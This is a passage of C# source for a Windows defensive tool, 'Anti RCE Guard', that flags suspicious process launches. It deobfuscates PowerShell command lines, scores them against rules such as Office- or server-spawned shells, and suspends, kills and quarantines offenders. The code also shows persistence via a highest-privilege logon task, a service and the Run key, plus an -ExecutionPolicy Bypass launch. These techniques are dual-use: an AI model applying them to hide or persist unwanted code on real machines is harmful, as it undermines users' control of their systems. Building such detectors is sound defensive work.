                        "/Create /TN " + TaskName + " /SC ONLOGON /RL HIGHEST /TR \"\\\"" + exe + "\\\"" + flags + "\" /F",
                        out code);
                    if (code == 0)
                    {
                        Console.WriteLine("  Added scheduled task: " + command);
                        Console.WriteLine("  Task runs at logon with highest privileges.");
                        Console.WriteLine("  SHA256 of file: " + Sha256File(exe));
                        return;
                    }
                    Debug("schtasks failed: " + output);
                    Console.WriteLine("  Scheduled task failed; falling back to HKCU Run.");
                }
                else
                {
                    Console.WriteLine("  Not elevated: using HKCU Run (lower protection).");
                }

                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(
                    @"Software\Microsoft\Windows\CurrentVersion\Run", true))
                {
                    if (key == null) { Console.WriteLine("  Could not open Startup registry key."); return; }
                    key.SetValue(AppName, command);
                }
                Console.WriteLine("  Added to Startup: " + command);
                Console.WriteLine("  SHA256 of file: " + Sha256File(exe));
            }
            catch (Exception ex)
            {
                Debug("ToggleStartup: " + ex.ToString());
                Console.WriteLine("  Startup error: " + ex.Message);
            }
        }

        static bool ServiceExists()
        {
            try
            {
                int code;
                RunTool(Path.Combine(Environment.SystemDirectory, "sc.exe"),
                    "query " + AppName, out code);
                return code == 0;
            }
            catch (Exception ex) { Debug("ServiceExists: " + ex.Message); return false; }
        }

        static bool InstallService(string exe, bool active, bool verbose)
        {
            try
            {
                if (string.IsNullOrEmpty(exe) || !File.Exists(exe))
                {
                    if (verbose) Console.WriteLine("  Service install: executable not found.");
                    return false;
                }

                string sc = Path.Combine(Environment.SystemDirectory, "sc.exe");
                string bin = "\"" + exe + "\" --service" + (active ? " --active" : "");
                int code;
                string output;

                if (!ServiceExists())
                {
                    


                    string create = "create " + AppName +
                        " binPath= \"\\\"" + exe + "\\\" --service" + (active ? " --active" : "") + "\"" +
                        " start= auto DisplayName= \"Anti RCE Guard\"";
                    output = RunTool(sc, create, out code);
                    if (code != 0)
                    {
                        Debug("sc create: " + output);
                        if (verbose) Console.WriteLine("  sc create failed: " + output.Trim());
                        return false;
                    }
                }

                RunTool(sc, "description " + AppName + " \"Anti RCE Guard - process and script tripwire\"", out code);
                RunTool(sc, "failure " + AppName +
                    " reset= 86400 actions= restart/5000/restart/10000/restart/30000", out code);
                RunTool(sc, "start " + AppName, out code);
                if (code != 0)
                {
                    
                    output = RunTool(sc, "query " + AppName, out code);
                    if (code != 0)
                    {
                        if (verbose) Console.WriteLine("  Service installed but did not start. Run: sc start " + AppName);
                        return true;
                    }
                }

                Debug("Service installed: " + bin);
                return true;
            }
            catch (Exception ex)
            {
                Debug("InstallService: " + ex.ToString());
                if (verbose) Console.WriteLine("  Service install error: " + ex.Message);
                return false;
            }
        }

        static bool UninstallService(bool verbose)
        {
            try
            {
                if (!ServiceExists())
                {
                    if (verbose) Console.WriteLine("  Service is not installed.");
                    return true;
                }
                string sc = Path.Combine(Environment.SystemDirectory, "sc.exe");
                int code;
                RunTool(sc, "stop " + AppName, out code);
                Thread.Sleep(3000);
                string output = RunTool(sc, "delete " + AppName, out code);
                if (code != 0)
                {
                    Debug("sc delete: " + output);
                    if (verbose) Console.WriteLine("  sc delete failed: " + output.Trim());
                    
                    int q;
                    RunTool(sc, "query " + AppName, out q);
                    if (q == 0) return false;   
                    return true;                
                }
                if (verbose) Console.WriteLine("  Removed Windows service: " + AppName);
                return true;
            }
            catch (Exception ex)
            {
                Debug("UninstallService: " + ex.ToString());
                if (verbose) Console.WriteLine("  Service removal error: " + ex.Message);
                return false;
            }
        }

        static bool ScheduledTaskExists()
        {
            try
            {
                int code;
                RunTool("schtasks.exe", "/Query /TN " + TaskName, out code);
                return code == 0;
            }
            catch (Exception ex) { Debug("ScheduledTaskExists: " + ex.Message); return false; }
        }

        static void DeleteScheduledTask()
        {
            try
            {
                int code;
                RunTool("schtasks.exe", "/Delete /TN " + TaskName + " /F", out code);
            }
            catch (Exception ex) { Debug("DeleteScheduledTask: " + ex.Message); }
        }

        static bool RunKeyExists()
        {
            try
            {
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(
                    @"Software\Microsoft\Windows\CurrentVersion\Run", false))
                {
                    return key != null && key.GetValue(AppName) != null;
                }
            }
            catch (Exception ex) { Debug("RunKeyExists: " + ex.Message); return false; }
        }

        static void DeleteRunKey()
        {
            try
            {
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(
                    @"Software\Microsoft\Windows\CurrentVersion\Run", true))
                {
                    if (key != null) key.DeleteValue(AppName, false);
                }
            }
            catch (Exception ex) { Debug("DeleteRunKey: " + ex.Message); }
        }

        static string RunTool(string file, string args, out int exitCode, int timeoutMs = 8000)
        {
            exitCode = -1;
            try
            {
                ProcessStartInfo psi = new ProcessStartInfo(file, args);
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                psi.RedirectStandardOutput = true;
                psi.RedirectStandardError = true;
                using (Process p = Process.Start(psi))
                {
                    string output = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
                    if (!p.WaitForExit(timeoutMs))
                    {
                        try { p.Kill(); } catch (Exception) { }
                    }
                    exitCode = p.HasExited ? p.ExitCode : -1;
                    return output;
                }
            }
            catch (Exception ex)
            {
                Debug("RunTool " + file + ": " + ex.Message);
                return "";
            }
        }

        
        
        
        
        static void RunOsHardening(bool apply, bool whatIf)
        {
            string ps = FindPowerShell();
            string script = FindOsHardeningScript();
            if (string.IsNullOrEmpty(ps) || !File.Exists(ps))
            {
                Console.WriteLine("  OS hardening skipped: powershell.exe not found.");
                return;
            }
            if (string.IsNullOrEmpty(script) || !File.Exists(script))
            {
                Console.WriteLine("  OS hardening skipped: hardening script not found (PersonalHardening.ps1 / OSHardening.ps1).");
                return;
            }

            string flags = apply ? "-Apply" : "-AuditOnly";
            if (apply && !IsAdmin()) { Console.WriteLine("  OS hardening apply needs Administrator."); return; }
            if (whatIf) flags += " -WhatIf";

            string args = "-NoProfile -ExecutionPolicy Bypass -File \"" + script + "\" " + flags;
            Console.WriteLine("  OS hardening: " + Path.GetFileName(script) + " " + flags + "  [" + script + "]");
            int code;
            string output = RunTool(ps, args, out code, 120000);
            Console.WriteLine(output.TrimEnd());
            Console.WriteLine("  OS hardening finished (exit=" + code + ").");
            Debug("RunOsHardening: exit=" + code + " " + flags);
        }

        static string FindPowerShell()
        {
            string sys = Environment.SystemDirectory;
            string v1 = Path.Combine(sys, @"WindowsPowerShell\v1.0\powershell.exe");
            if (File.Exists(v1)) return v1;
            
            return "powershell.exe";
        }

        static string FindOsHardeningScript()
        {
            string baseDir = AppDomain.CurrentDomain.BaseDirectory;
            string cwd = Environment.CurrentDirectory;
            string[] candidates =
            {
                Path.Combine(baseDir, "PersonalHardening.ps1"),
                Path.Combine(baseDir, "OSHardening.ps1"),
                Path.Combine(baseDir, "..", "PersonalHardening.ps1"),
                Path.Combine(baseDir, "..", "OSHardening.ps1"),
                Path.Combine(baseDir, "anti_rce", "PersonalHardening.ps1"),
                Path.Combine(baseDir, "anti_rce", "OSHardening.ps1"),
                Path.Combine(cwd, "PersonalHardening.ps1"),
                Path.Combine(cwd, "OSHardening.ps1"),
                Path.Combine(cwd, "anti_rce", "PersonalHardening.ps1"),
                Path.Combine(cwd, "anti_rce", "OSHardening.ps1"),
            };
            foreach (string c in candidates)
            {
                try { if (File.Exists(c)) return Path.GetFullPath(c); }
                catch (Exception) { }
            }
            return Path.Combine(baseDir, "PersonalHardening.ps1");
        }

        static void SignAllowlist()
        {
            try
            {
                if (!File.Exists(AllowlistPath)) File.WriteAllText(AllowlistPath, "# path:<exe> | pair:<exe>|<cmdline-sha256> | hash:<cmdline-sha256>" + Environment.NewLine, Encoding.UTF8);
                byte[] key;
                if (File.Exists(AllowlistKeyPath)) key = File.ReadAllBytes(AllowlistKeyPath);
                else
                {
                    key = new byte[32];
                    using (RandomNumberGenerator rng = RandomNumberGenerator.Create()) rng.GetBytes(key);
                    File.WriteAllBytes(AllowlistKeyPath, key);
                }
                using (HMACSHA256 h = new HMACSHA256(key))
                {
                    string mac = BitConverter.ToString(h.ComputeHash(File.ReadAllBytes(AllowlistPath))).Replace("-", "").ToLowerInvariant();
                    File.WriteAllText(AllowlistHmacPath, mac, Encoding.UTF8);
                    Console.WriteLine("  Signed allowlist: " + mac);
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("  Sign failed: " + ex.Message);
            }
        }

        static bool VerifyAllowlistHmac()
        {
            
            if (!File.Exists(AllowlistPath)) return true;

            




            bool signingEnabled = File.Exists(AllowlistKeyPath) || _requireSignedAllowlist;
            if (!signingEnabled) return true;

            if (!File.Exists(AllowlistKeyPath) || !File.Exists(AllowlistHmacPath))
            {
                Debug("Allowlist signature policy is on but key/HMAC file is missing");
                return false;
            }

            try
            {
                byte[] key = File.ReadAllBytes(AllowlistKeyPath);
                byte[] stored = Encoding.ASCII.GetBytes(File.ReadAllText(AllowlistHmacPath).Trim());
                using (HMACSHA256 h = new HMACSHA256(key))
                {
                    string mac = BitConverter.ToString(h.ComputeHash(File.ReadAllBytes(AllowlistPath)))
                        .Replace("-", "").ToLowerInvariant();
                    byte[] computed = Encoding.ASCII.GetBytes(mac);
                    return ConstantTimeEquals(computed, stored);
                }
            }
            catch (Exception ex) { Debug("VerifyAllowlistHmac: " + ex.Message); return false; }
        }

        
        static bool ConstantTimeEquals(byte[] a, byte[] b)
        {
            if (a == null || b == null) return false;
            int diff = a.Length ^ b.Length;
            int max = Math.Max(a.Length, b.Length);
            for (int i = 0; i < max; i++)
            {
                byte ca = i < a.Length ? a[i] : (byte)0;
                byte cb = i < b.Length ? b[i] : (byte)0;
                diff |= ca ^ cb;
            }
            return diff == 0;
        }

        static void LoadAllowlist()
        {
            if (!File.Exists(AllowlistPath)) { _allowlistHmacFailed = false; return; }

            
            
            if (!VerifyAllowlistHmac())
            {
                SetColor(ConsoleColor.Red);
                Console.WriteLine("  WARNING: allowlist signature mismatch - ignoring allowlist");
                ResetColor();
                Debug("Allowlist HMAC mismatch");
                _allowlistHmacFailed = true;
                return;
            }

            
            HashSet<string> newHashes = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            HashSet<string> newPaths = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            HashSet<string> newPairs = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            try
            {
                foreach (string raw in File.ReadAllLines(AllowlistPath))
                {
                    string line = raw.Trim();
                    if (string.IsNullOrEmpty(line) || line.StartsWith("#")) continue;
                    int i = line.IndexOf(':');
                    if (i <= 0) continue;
                    string kind = line.Substring(0, i).Trim().ToLowerInvariant();
                    string value = line.Substring(i + 1).Trim();
                    if (string.IsNullOrEmpty(value)) continue;

                    if (kind == "hash") newHashes.Add(value.ToLowerInvariant());
                    else if (kind == "path") newPaths.Add(NormalizePath(value));
                    else if (kind == "pair")
                    {
                        int bar = value.IndexOf('|');
                        if (bar <= 0) continue;
                        string p = NormalizePath(value.Substring(0, bar));
                        string h = value.Substring(bar + 1).Trim().ToLowerInvariant();
                        if (p.Length > 0 && h.Length > 0) newPairs.Add(p + "|" + h);
                    }
                }
            }
            catch (Exception ex)
            {
                Debug("LoadAllowlist: " + ex.ToString());
                _allowlistHmacFailed = true;
                return;
            }

            lock (Gate)
            {
                AllowHashes.Clear(); foreach (string h in newHashes) AllowHashes.Add(h);
                AllowPaths.Clear(); foreach (string p in newPaths) AllowPaths.Add(p);
                AllowPairs.Clear(); foreach (string pr in newPairs) AllowPairs.Add(pr);
            }
            _allowlistHmacFailed = false;
        }

        static DateTime _lastReload = DateTime.MinValue;
        static readonly object _reloadLock = new object();

        
        
        static void OnAllowlistChanged()
        {
            lock (_reloadLock)
            {
                if ((DateTime.UtcNow - _lastReload).TotalSeconds < 2) return;
                _lastReload = DateTime.UtcNow;
            }
            if (!ThreadPool.QueueUserWorkItem(delegate
            {
                Thread.Sleep(200);
                ReloadAllowlistSafe();
            }))
            {
                Debug("OnAllowlistChanged: thread pool full, retrying inline");
                ReloadAllowlistSafe();
            }
        }

        static void ReloadAllowlistSafe()
        {
            bool wasFailed = _allowlistHmacFailed;
            _allowlistHmacFailed = false;
            LoadAllowlist();
            if (wasFailed && !_allowlistHmacFailed)
                Console.WriteLine("  Allowlist reloaded successfully.");
            else if (_allowlistHmacFailed)
                Console.WriteLine("  Allowlist reload FAILED (HMAC/malformed). Keeping old set.");
        }

        static string NormalizePath(string p)
        {
            if (string.IsNullOrEmpty(p)) return "";
            try
            {
                string s = p.Trim().Trim('"');
                
                if (s.StartsWith(@"\\?\")) s = s.Substring(4);
                else if (s.StartsWith(@"\??\")) s = s.Substring(4);
                if (s.StartsWith(@"\\.\")) s = s.Substring(4);
                if (s.StartsWith(@"\\?\UNC\")) s = @"\\" + s.Substring(8);
                return Path.GetFullPath(s).TrimEnd('\\', '/').ToLowerInvariant();
            }
            catch (Exception) { return p.Trim().Trim('"').ToLowerInvariant(); }
        }

        static string GetOriginalName(string exe)
        {
            if (string.IsNullOrEmpty(exe)) return "";
            string cached;
            if (OriginalNameCache.TryGet(exe, out cached)) return cached;
            string value = "";
            try
            {
                FileVersionInfo vi = FileVersionInfo.GetVersionInfo(exe);
                value = vi.OriginalFilename ?? "";
            }
            catch (Exception) { }
            OriginalNameCache.Set(exe, value);
            return value;
        }

        static bool IsSigned(string exe)
        {
            if (string.IsNullOrEmpty(exe)) return false;
            bool cached;
            if (SignatureCache.TryGet(exe, out cached)) return cached;
            bool ok = false;
            try
            {
                System.Security.Cryptography.X509Certificates.X509Certificate.CreateFromSignedFile(exe);
                ok = true;
            }
            catch (Exception) { ok = false; }
            SignatureCache.Set(exe, ok);
            return ok;
        }

         


        static bool IsTrustedSigned(string file)
        {
            System.Security.Cryptography.X509Certificates.X509Certificate2 cert = null;
            try
            {
                cert = new System.Security.Cryptography.X509Certificates.X509Certificate2(
                    System.Security.Cryptography.X509Certificates.X509Certificate.CreateFromSignedFile(file));
            }
            catch (Exception) { return false; }

            try
            {
                System.Security.Cryptography.X509Certificates.X509Chain chain =
                    new System.Security.Cryptography.X509Certificates.X509Chain();
                chain.ChainPolicy.RevocationMode =
                    System.Security.Cryptography.X509Certificates.X509RevocationMode.NoCheck;
                bool built = chain.Build(cert);
                return built;
            }
            catch (Exception) { return false; }
        }

        static bool IsUnderSystem32(string exe)
        {
            string p = NormalizePath(exe);
            if (p.Length == 0) return false;
            string sys = NormalizePath(Environment.SystemDirectory);
            string wow = NormalizePath(Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.Windows), "SysWOW64"));
            return p.StartsWith(sys + "\\") || p.StartsWith(wow + "\\");
        }

        static bool IsNoisyDevRule(string name)
        {
            return name == "csc_compile" || name == "installutil" || name == "cmd_quote_amp_chain";
        }

        static bool IsDevParent(string parent)
        {
            string p = (parent ?? "").ToLowerInvariant();
            return p == "devenv.exe" || p == "msbuild.exe";
        }

        static bool IsPrintableRatio(string s)
        {
            if (string.IsNullOrEmpty(s)) return false;
            int printable = 0;
            foreach (char c in s) if (c >= 0x20 && c != 0x7f) printable++;
            return printable * 100 / s.Length > 85;
        }

        
        
        
        static string Normalize(string input)
        {
            if (string.IsNullOrEmpty(input)) return "";
            string t = input.Length > MaxInput ? input.Substring(0, MaxInput) : input;
            
            
            try { t = t.Normalize(NormalizationForm.FormKC); } catch (Exception) { }

            t = t.Replace("`", "");
            t = Regex.Replace(t, @"['""]\s*\+\s*['""]", "", RegexOptions.IgnoreCase, RxTimeout);

            
            t = Regex.Replace(t, @"\[char\]\s*(?:0x([0-9A-Fa-f]{2,4})|([0-9]{2,3}))\b",
                delegate(Match m)
                {
                    try
                    {
                        int code = m.Groups[1].Success
                            ? Convert.ToInt32(m.Groups[1].Value, 16)
                            : int.Parse(m.Groups[2].Value);
                        return ((char)code).ToString();
                    }
                    catch (Exception) { return m.Value; }
                }, RegexOptions.IgnoreCase, RxTimeout);

            
            t = Regex.Replace(t, @"(?:0x[0-9A-Fa-f]{2}\s*,\s*){2,}0x[0-9A-Fa-f]{2}",
                delegate(Match m) { return DecodeByteList(m.Value, true); },
                RegexOptions.IgnoreCase, RxTimeout);
            t = Regex.Replace(t, @"(?:[0-9]{2,3}\s*,\s*){2,}[0-9]{2,3}",
                delegate(Match m) { return DecodeByteList(m.Value, false); },
                RegexOptions.IgnoreCase, RxTimeout);

            
            t = Regex.Replace(t, @"\(\s*((?:['""][^'""]*['""]\s*,\s*)+['""][^'""]*['""])\s*\)\s*-join\s*(?:''|"""")?",
                delegate(Match m)
                {
                    StringBuilder sb = new StringBuilder();
                    foreach (Match part in new Regex(@"['""]([^'""]*)['""]",
                        RegexOptions.IgnoreCase, RxTimeout).Matches(m.Groups[1].Value))
                        sb.Append(part.Groups[1].Value);
                    return sb.ToString();
                }, RegexOptions.IgnoreCase, RxTimeout);

            
            string decoded = t;
            for (int round = 0; round < 2; round++)
            {
                StringBuilder extra = new StringBuilder();
                foreach (Match m in new Regex(@"[A-Za-z0-9+/=]{40,}",
                    RegexOptions.IgnoreCase, RxTimeout).Matches(decoded))
                {
                    try
                    {
                        byte[] b = Convert.FromBase64String(m.Value);
                        if (b.Length < 8) continue;
                        foreach (Encoding enc in new Encoding[] { Encoding.Unicode, Encoding.UTF8, Encoding.ASCII })
                        {
                            string s = enc.GetString(b);
                            if (IsPrintableRatio(s)) extra.Append(" ").Append(s);
                        }
                    }
                    catch (Exception) { }
                }
                string next = decoded + " " + extra.ToString();
                if (next.Length == decoded.Length) break;
                decoded = next;
            }

            if (decoded.Length > MaxInput) decoded = decoded.Substring(0, MaxInput);
            return Regex.Replace(decoded, @"\s+", " ", RegexOptions.None, RxTimeout);
        }

        static string DecodeByteList(string list, bool hex)
        {
            try
            {
                StringBuilder sb = new StringBuilder();
                foreach (string part in new Regex(@"\s*,\s*", RegexOptions.None, RxTimeout).Split(list))
                {
                    string p = part.Trim();
                    if (p.Length == 0) continue;
                    int code = hex ? Convert.ToInt32(p, 16) : int.Parse(p);
                    if (code < 0 || code > 255) return list;
                    sb.Append((char)code);
                }
                return sb.ToString();
            }
            catch (Exception) { return list; }
        }

        static string[] Aliases(string name, string original, string exe)
        {
            HashSet<string> set = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            if (!string.IsNullOrEmpty(name)) set.Add(name);
            if (!string.IsNullOrEmpty(original)) set.Add(original);
            if (!string.IsNullOrEmpty(exe))
            {
                try { set.Add(Path.GetFileName(exe)); } catch (Exception) { }
            }
            return set.ToArray();
        }

        static bool ScopeMatches(string[] scope, string[] aliases)
        {
            foreach (string s in scope)
                foreach (string a in aliases)
                    if (s.Equals(a, StringComparison.OrdinalIgnoreCase)) return true;
            return false;
        }

        static void AddRule(ref Verdict v, string name, int weight)
        {
            v.Score += weight;
            v.Rules = v.Rules.Length == 0 ? name : v.Rules + "," + name;
            if (weight >= 3) v.High = true;
        }

        static int ParentScore(string parent, string child, out string ruleName)
        {
            ruleName = "";
            string p = (parent ?? "").ToLowerInvariant();
            string c = (child ?? "").ToLowerInvariant();
            if (p.Length == 0 || c.Length == 0) return 0;
            if (!ShellChildren.Contains(c)) return 0;

            if (ServerParents.Contains(p)) { ruleName = "server_spawns_shell"; return 4; }
            if (OfficeParents.Contains(p)) { ruleName = "office_spawns_shell"; return 3; }
            if (BrowserParents.Contains(p)) { ruleName = "browser_spawns_shell"; return 3; }
            return 0;
        }

        static Verdict Evaluate(string name, string cmdLine, string exe, string source,
                                string original, string parent)
        {
            Verdict v = new Verdict { Score = 0, Rules = "", High = false };
            string[] aliases = Aliases(name, original, exe);
            string normalized = "";
            try { normalized = Normalize(cmdLine); }
            catch (RegexMatchTimeoutException) { AddRule(ref v, "normalize_timeout", 4); }
            catch (Exception ex) { Debug("Normalize: " + ex.Message); }
            string haystack = cmdLine + " " + normalized;
            bool devParent = IsDevParent(parent);
            Stopwatch budget = Stopwatch.StartNew();

            foreach (Rule r in Rules)
            {
                if (budget.ElapsedMilliseconds > 2000)
                {
                    AddRule(ref v, "evaluation_budget_exceeded", 1);
                    break;
                }
                if (r.ScriptOnly && source != "script_block") continue;
                if (r.Scope != null && !ScopeMatches(r.Scope, aliases)) continue;
                if (devParent && IsNoisyDevRule(r.Name)) continue;

                try
                {
                    if (r.Pattern.IsMatch(haystack)) AddRule(ref v, r.Name, r.Weight);
                }
                catch (RegexMatchTimeoutException)
                {
                    AddRule(ref v, "regex_timeout:" + r.Name, 4);
                }
                catch (Exception ex)
                {
                    Debug("Evaluate/" + r.Name + ": " + ex.Message);
                }
            }

            
            
            
            if (SystemNames.Contains(name) && !string.IsNullOrEmpty(exe) && !IsUnderSystem32(exe))
                AddRule(ref v, "system_name_outside_system32", 4);

            
            if (SystemNames.Contains(name) && !string.IsNullOrEmpty(exe) && !IsUnderSystem32(exe) && !IsSigned(exe))
                AddRule(ref v, "unsigned_impersonation", 2);

            string parentRule;
            int parentScore = ParentScore(parent, name, out parentRule);
            if (parentScore > 0) AddRule(ref v, parentRule, parentScore);

            return v;
        }

        static bool IsCandidate(string name, string original, string exe, string parent)
        {
            string[] aliases = Aliases(name, original, exe);
            foreach (Rule r in Rules)
                if (r.Scope != null && ScopeMatches(r.Scope, aliases)) return true;
            if (SystemNames.Contains(name) && !string.IsNullOrEmpty(exe) && !IsUnderSystem32(exe)) return true;
            string rule;
            if (ParentScore(parent, name, out rule) > 0) return true;
            return false;
        }

        static string GetNameByPid(int pid)
        {
            string key = pid.ToString();
            string cached;
            if (NameCache.TryGet(key, out cached)) return cached;
            string name = "";
            try
            {
                using (ManagementObjectSearcher s = new ManagementObjectSearcher(
                    "SELECT Name FROM Win32_Process WHERE ProcessId = " + pid))
                {
                    foreach (ManagementObject o in s.Get())
                    {
                        name = o["Name"] == null ? "" : o["Name"].ToString();
                        break;
                    }
                }
            }
            catch (Exception ex) { Debug("GetNameByPid: " + ex.Message); }
            NameCache.Set(key, name);
            return name;
        }

        static string GetOwner(ManagementObject obj)
        {
            if (obj == null) return "";
            try
            {
                using (ManagementBaseObject p = obj.InvokeMethod("GetOwner", null, null))
                {
                    if (p == null) return "";
                    string u = p["User"] == null ? "" : p["User"].ToString();
                    string d = p["Domain"] == null ? "" : p["Domain"].ToString();
                    return string.IsNullOrEmpty(u) ? "" : d + "\\" + u;
                }
            }
            catch (Exception ex) { Debug("GetOwner: " + ex.Message); return ""; }
        }

        static string GetOwnerByPid(int pid)
        {
            string key = pid.ToString();
            string cached;
            if (OwnerCache.TryGet(key, out cached)) return cached;
            string user = "";
            try
            {
                using (ManagementObjectSearcher s = new ManagementObjectSearcher(
                    "SELECT * FROM Win32_Process WHERE ProcessId = " + pid))
                {
                    foreach (ManagementObject o in s.Get()) { user = GetOwner(o); break; }
                }
            }
            catch (Exception ex) { Debug("GetOwnerByPid: " + ex.Message); }
            OwnerCache.Set(key, user);
            return user;
        }

        
        
        static string Owner(EventInfo ev)
        {
            if (!string.IsNullOrEmpty(ev.User)) return ev.User;
            string user = "";
            ManagementObject mo = ev.Wmi as ManagementObject;
            if (mo != null) user = GetOwner(mo);
            if (string.IsNullOrEmpty(user) && ev.Pid > 0) user = GetOwnerByPid(ev.Pid);
            ev.User = user ?? "";
            return ev.User;
        }

        static string Truncate(string s, int max)
        {
            if (string.IsNullOrEmpty(s)) return "";
            return s.Length <= max ? s : s.Substring(0, max);
        }

        static string CleanCell(string s)
        {
            if (s == null) return "";
            StringBuilder sb = new StringBuilder(s.Length);
            foreach (char c in s)
            {
                if (c == '\t' || c == '\r' || c == '\n') sb.Append(' ');
                else if (c < 0x20 || c == 0x7f) continue;
                else sb.Append(c);
            }
            string r = sb.ToString();
            if (r.Length > MaxCell)
            {
                int half = MaxCell / 2;
                r = r.Substring(0, half) + " ... " + r.Substring(r.Length - half);
            }
            if (r.Length > 0 && (r[0] == '=' || r[0] == '+' || r[0] == '-' || r[0] == '@'))
                r = "'" + r;
            return r;
        }

        static string Csv(string s)
        {
            string c = CleanCell(s);
            return "\"" + c.Replace("\"", "\"\"") + "\"";
        }

        static void RotateLogIfNeeded()
        {
            try
            {
                if (!File.Exists(LogPath) || new FileInfo(LogPath).Length < MaxLogBytes) return;
                string old = LogPath + ".1";
                if (File.Exists(old)) File.Delete(old);
                File.Move(LogPath, old);
                _lastEntryHash = "genesis";
            }
            catch (Exception ex) { Debug("RotateLog: " + ex.Message); }
        }

        
        
        static void LoadLastLogHash()
        {
            try
            {
                if (!File.Exists(LogPath)) return;
                string last = null;
                
                using (FileStream fs = new FileStream(LogPath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                {
                    long len = fs.Length;
                    int tail = (int)Math.Min(len, 8192);
                    if (tail <= 0) return;
                    fs.Seek(len - tail, SeekOrigin.Begin);
                    byte[] buf = new byte[tail];
                    int read = fs.Read(buf, 0, tail);
                    string chunk = Encoding.UTF8.GetString(buf, 0, read);
                    foreach (string line in chunk.Split(new[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
                        if (!string.IsNullOrWhiteSpace(line)) last = line;
                }
                if (last == null) return;
                int end = last.LastIndexOf('"');
                if (end <= 0) return;
                int start = last.LastIndexOf('"', end - 1);
                if (start < 0 || start + 1 >= end) return;
                string candidate = last.Substring(start + 1, end - start - 1);
                if (candidate.Length == 64) _lastEntryHash = candidate;
            }
            catch (Exception ex) { Debug("LoadLastLogHash: " + ex.Message); }
        }

        static void WriteLog(string source, int pid, string name, string user, string exe,
                             int score, string rules, string hash, string action, string cmdline)
        {
            lock (LogLock)
            {
                string row = string.Join(",",
                    Csv(DateTime.UtcNow.ToString("o")), Csv(source), Csv(pid.ToString()),
                    Csv(name), Csv(user), Csv(exe), Csv(score.ToString()), Csv(rules),
                    Csv(hash), Csv(action), Csv(cmdline));

                string entry = Sha256Hex(_lastEntryHash + "|" + row);

                try
                {
                    RotateLogIfNeeded();
                    bool isNew = !File.Exists(LogPath) || new FileInfo(LogPath).Length == 0;
                    StringBuilder line = new StringBuilder();
                    if (isNew)
                        line.AppendLine("time_utc,source,pid,name,user,exe,score,rules,cmd_sha256,action,cmdline,prev_hash,entry_hash");
                    line.Append(row).Append(",").Append(Csv(_lastEntryHash)).Append(",").Append(Csv(entry));
                    File.AppendAllText(LogPath, line.ToString() + Environment.NewLine, Encoding.UTF8);
                    _lastEntryHash = entry;
                }
                catch (Exception ex)
                {
                    Debug("WriteLog: " + ex.Message);
                    try
                    {
                        File.AppendAllText(Path.Combine(DataDir, "anti_rce_audit.fallback.log"),
                            DateTime.UtcNow.ToString("o") + " " + row + Environment.NewLine, Encoding.UTF8);
                    }
                    catch (Exception) { }
                }
            }
        }

        static IntPtr SuspendProcess(int pid)
        {
            IntPtr h = OpenProcess(PROCESS_SUSPEND_RESUME, false, pid);
            if (h == IntPtr.Zero) return IntPtr.Zero;
            uint status = NtSuspendProcess(h);
            if (status != 0)
            {
                Debug("NtSuspendProcess pid " + pid + " ntstatus=" + status.ToString("x8"));
                CloseHandle(h);
                return IntPtr.Zero;
            }
            lock (Gate) { _suspendedPids.Add(pid); }
            return h;
        }

        static void ResumeAndClose(IntPtr h, int pid)
        {
            if (h == IntPtr.Zero) return;
            try { NtResumeProcess(h); } catch (Exception) { }
            CloseHandle(h);
            lock (Gate) { _suspendedPids.Remove(pid); }
        }

        static List<int> GetDescendants(int pid)
        {
            List<int> result = new List<int>();
            try
            {
                using (ManagementObjectSearcher s = new ManagementObjectSearcher(
                    "SELECT ProcessId FROM Win32_Process WHERE ParentProcessId = " + pid))
                {
                    foreach (ManagementObject o in s.Get())
                    {
                        int child = Convert.ToInt32(o["ProcessId"]);
                        result.Add(child);
                        result.AddRange(GetDescendants(child));
                    }
                }
            }
            catch (Exception ex) { Debug("GetDescendants: " + ex.Message); }
            return result;
        }

        // Block suspicious files: kill first, then quarantine. Never quarantine
        // OS binaries, signed binaries, AntiRceGuard itself, or anything that
        // cannot be moved. Detection-only / dry-run never reaches here.
        static bool QuarantineSuspiciousFile(string exePath, string expectedName, int pid)
        {
            if (!_active || string.IsNullOrEmpty(exePath) || !File.Exists(exePath)) return false;
            if (IsUnderSystem32(exePath)) return false;
            if (IsSigned(exePath)) return false;
            try { if (NormalizePath(exePath) == NormalizePath(GetExePath())) return false; } catch (Exception) { }

            try
            {
                string qdir = Path.Combine(DataDir, "quarantine");
                Directory.CreateDirectory(qdir);
                try { File.SetAttributes(exePath, FileAttributes.Normal); } catch (Exception) { }
                string dest = Path.Combine(qdir,
                    DateTime.UtcNow.ToString("yyyyMMdd_HHmmss") + "_" +
                    Guid.NewGuid().ToString("N") + "_" + Path.GetFileName(exePath) + ".quar");
                File.Move(exePath, dest);
                WriteLog("quarantine", pid, expectedName, "", exePath, 0,
                         "suspicious_file_quarantined", Sha256Short(exePath), "quarantined",
                         "src=" + exePath + " dst=" + dest);
                return true;
            }
            catch (Exception ex)
            {
                Debug("QuarantineSuspiciousFile " + exePath + ": " + ex.Message);
                return false;
            }
        }

        static bool SafeTerminate(int pid, string expectedName, DateTime evidenceTime, out string action)
        {
            action = "logged";
            Process proc = null;
            try
            {
                proc = Process.GetProcessById(pid);
                DateTime started;
                try { started = proc.StartTime.ToUniversalTime(); }
                catch (Exception) { started = evidenceTime; }

                
                
                string exePath;
                try { exePath = proc.MainModule.FileName; }
                catch (Exception) { exePath = ""; }

                
                if (started > evidenceTime.ToUniversalTime().AddSeconds(5) ||
                    (DateTime.UtcNow.ToUniversalTime() - started).TotalSeconds > 86400)
                {
                    action = "terminate_skipped_pid_reuse";
                    return false;
                }

                string[] aliases = Aliases(expectedName, GetOriginalName(exePath), exePath);
                if (!string.IsNullOrEmpty(expectedName) && !aliases.Contains(expectedName))
                {
                    action = "terminate_skipped_name_mismatch";
                    return false;
                }

                foreach (int child in GetDescendants(pid))
                {
                    try { using (Process cp = Process.GetProcessById(child)) cp.Kill(); }
